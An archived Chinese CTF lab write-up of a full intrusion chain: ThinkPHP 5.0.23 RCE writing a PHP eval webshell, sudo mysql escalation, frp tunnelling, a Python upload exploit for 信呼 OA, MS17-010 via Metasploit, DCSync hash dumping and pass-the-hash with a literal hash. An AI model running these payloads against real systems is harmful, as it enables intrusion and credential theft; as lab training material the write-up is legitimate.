---
title: 春秋云镜-Initial
author: butt3rf1y
blog_name: (｡･ω･｡)Welcome~
blog_url: https://buutt3rf1y.github.io/
source_url: https://buutt3rf1y.github.io/2025/07/18/%E6%98%A5%E7%A7%8B%E4%BA%91%E9%95%9C-Initial
published_at: '2025-07-18'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- 内网渗透 DCSync MS17-010
summary: 文件上传、DCSync
license: 版权归原作者所有
content_hash: sha256:c5646dfba86a67d602baa1fc2d2bc463d522befb148c98577819e0a1f4d074d9
---

> **原文标题**：春秋云镜-Initial
> **作者 / 博客**：butt3rf1y（[(｡･ω･｡)Welcome~](https://buutt3rf1y.github.io/)）
> **原文链接**：<https://buutt3rf1y.github.io/2025/07/18/%E6%98%A5%E7%A7%8B%E4%BA%91%E9%95%9C-Initial>
> **发布日期**：2025-07-18 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

文件上传、DCSync

# 信息收集

## nmap

```bash
└─# nmap -sS -sV -Pn -A 39.99.133.101
Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-07-18 00:59 CST
Nmap scan report for 39.99.133.101
Host is up (0.064s latency).
Not shown: 986 closed tcp ports (reset)
PORT     STATE    SERVICE        VERSION
22/tcp   open     ssh            OpenSSH 8.2p1 Ubuntu 4ubuntu0.5 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   3072 f5:ca:b4:23:30:80:1d:cf:ea:13:a0:d9:56:ff:f6:84 (RSA)
|   256 17:84:60:d7:a9:fc:e1:ec:ea:31:a3:8c:55:12:1f:85 (ECDSA)
|_  256 ed:73:ff:53:03:1f:b4:df:14:05:8c:40:64:7d:f2:1c (ED25519)
42/tcp   filtered nameserver
80/tcp   open     http           Apache httpd 2.4.41 ((Ubuntu))
|_http-title: Bootstrap Material Admin
|_http-server-header: Apache/2.4.41 (Ubuntu)
135/tcp  filtered msrpc
139/tcp  filtered netbios-ssn
445/tcp  filtered microsoft-ds
593/tcp  filtered http-rpc-epmap
1025/tcp filtered NFS-or-IIS
1068/tcp filtered instl_bootc
1434/tcp filtered ms-sql-m
3128/tcp filtered squid-http
4444/tcp filtered krb524
5800/tcp filtered vnc-http
5900/tcp filtered vnc
Aggressive OS guesses: Linux 2.6.32 (88%), Linux 2.6.39 (88%), Linux 3.10 - 3.12 (88%), Linux 3.4 (88%), Linux 3.5 (88%), Linux 4.4 (88%), Synology DiskStation Manager 5.1 (88%), WatchGuard Fireware 11.8 (88%), Linux 2.6.35 (87%), Linux 3.10 (87%)
No exact OS matches for host (test conditions non-ideal).
Network Distance: 12 hops
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

开了很多端口

## fscan

fscan 扫一下，thinkphp 5.0.23 版本，有漏洞，这是一个 rce

```cmd
D:\aWeb\fscan-main>.\fscan.exe -h 39.99.133.101

   ___                              _
  / _ \     ___  ___ _ __ __ _  ___| | __
 / /_\/____/ __|/ __| '__/ _` |/ __| |/ /
/ /_\\_____\__ \ (__| | | (_| | (__|   <
\____/     |___/\___|_|  \__,_|\___|_|\_\
                     fscan version: 1.8.4
start infoscan
39.99.133.101:22 open
39.99.133.101:80 open
[*] alive ports len is: 2
start vulscan
[*] WebTitle http://39.99.133.101      code:200 len:5578   title:Bootstrap Material Admin
[+] PocScan http://39.99.133.101 poc-yaml-thinkphp5023-method-rce poc1
已完成 2/2
[*] 扫描结束,耗时: 55.1963091s
```

# mysql 提权

```maxima
_method=__construct&filter[]=system&method=get&server[REQUEST_METHOD]=echo '%3C%3Fphp+%40eval%28%24_POST%5B1%5D%29%3B%3F%3E' >shell.php
```

![image-20250718043440601](https://img.dkdun.cn/v1/2025/12/607aabb350b45f53.png)

蚁剑连接，发现 sudo -l 有 mysql ，用 mysql 提权

```bash
sudo mysql -e '\! /bin/sh'
```

![image-20250718013242819](https://img.dkdun.cn/v1/2025/12/eae599b9a5466ee3.png)

拿到 flag01

```maxima
flag{60b53231-
```

# 内网扫描

靶机 IP 为

```accesslog
172.22.1.15
```

![image-20250718014053058](./images/01.png)

传 fscan 扫内网

![image-20250718015050474](https://img.dkdun.cn/v1/2025/12/2047f20b4fee62f4.png)

可以得出以下信息

```bash
xiaorang.lab 域
172.22.1.2  DC01 域控
172.22.1.18  信呼 OA
172.22.1.21 存在 MS17-010 漏洞
```

# frp 流量转发

上传 frp 把内网中的流量转发出来，上传 frps 和 frps.ini 到 vps，frpc 和 frpc.ini 到靶机

vps 先执行

```bash
./frps -c frps.ini
```

靶机执行

```bash
./frpc -c frpc.ini
```

已经转发出来了

![image-20250718030001184](https://img.dkdun.cn/v1/2025/12/c87734de4285881e.png)

配置 proxfixer，配置全局代理

![image-20250718030348756](https://img.dkdun.cn/v1/2025/12/21c92b3702bf7f09.png)

也可以用 [SwitchyOmega](chrome-extension://padekgcemlokbadohgkifijomclgjgif/options.html#!/about)，感觉这个更方便

# 文件上传

访问 172.22.1.18 是一个信呼的 OA 系统，可以弱口令 admin:admin123 登录系统，系统存在文件上传漏洞，同 exp 目录下创建 webshell 文件，然后执行 exp 自动上传加载路径

```pgsql
import requests
session = requests.session()
url_pre = 'http://172.22.1.18/'
url1 = url_pre + '?a=check&m=login&d=&ajaxbool=true&rnd=533953'
url2 = url_pre + '/index.php?a=upfile&m=upload&d=public&maxsize=100&ajaxbool=true&rnd=798913'
# url3 = url_pre + '/task.php?m=qcloudCos|runt&a=run&fileid=11'
data1 = {
    'rempass': '0',
    'jmpass': 'false',
    'device': '1625884034525',
    'ltype': '0',
    'adminuser': 'YWRtaW4=',
    'adminpass': 'YWRtaW4xMjM=',
    'yanzm': ''
}

r = session.post(url1, data=data1)
r = session.post(url2, files={'file': open('1.php', 'r+')})

filepath = str(r.json()['filepath'])
filepath = "/" + filepath.split('.uptemp')[0] + '.php'
id = r.json()['id']
url3 = url_pre + f'/task.php?m=qcloudCos|runt&a=run&fileid={id}'
r = session.get(url3)
r = session.get(url_pre + filepath + "?1=system('dir")
print(r.text)
print(filepath)
```

加载出路径

![image-20250718205453954](https://img.dkdun.cn/v1/2025/12/ca2d3a4648abee02.png)

蚁剑连接，在 Administrator 用户的目录下拿到 flag2

![image-20250718194206150](./images/02.webp)

```apache
flag02: 2ce3-4813-87d4-
```

# MS17-010

对 172.22.1.21 进行永恒之蓝攻击

```bash
proxychains msfconsole
search ms17-010
use exploit/windows/smb/ms17_010_eternalblue
set payload windows/x64/meterpreter/bind_tcp
set rhosts 172.22.1.21
run
```

拿到 shell，之后调用 mimikatz 的 kiwi 模块横向

```bash
load kiwi
kiwi_cmd lsadump::dcsync /domain:xiaorang.lab /all /csv
```

![image-20250718203336451](https://img.dkdun.cn/v1/2025/12/f7548133109a3a9b.png)

进行 DCSync 攻击，拿到域控 hash

拿 Administrator 用户的 hash，然后使用 crackmapexec 进行哈希传递攻击，实现 DC 域控上的任意命令执行获取 flag3

```llvm
proxychains crackmapexec smb 172.22.1.2 -u administrator -H10cf89a850fb1cdbe6bb432b859164c8 -d xiaorang.lab -x "type Users\Administrator\flag\flag03.txt"
```

![image-20250718203112160](./images/03.webp)

```avrasm
flag03: e8f88d0d43d6}
```

完整 flag

```maxima
flag{60b53231-2ce3-4813-87d4-e8f88d0d43d6}
```

# DCSync

参考 [域渗透-DCSync](https://3gstudent.github.io/%E5%9F%9F%E6%B8%97%E9%80%8F-DCSync)

DCSync 是利用 [DRS(Directory Replication Service)](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-drsr/f977faaa-673e-4f66-b9bf-48c640241d47) 协议通过 IDL_DRSGetNCChanges 从域控制器复制用户凭据，所以可以通过 DCSync 来导出所有用户的 hash 然后进行哈希传递攻击

**利用条件：**

获得以下任一用户的权限：

```arcade
Administrators组内的用户
Domain Admins组内的用户
Enterprise Admins组内的用户
域控制器的计算机
```
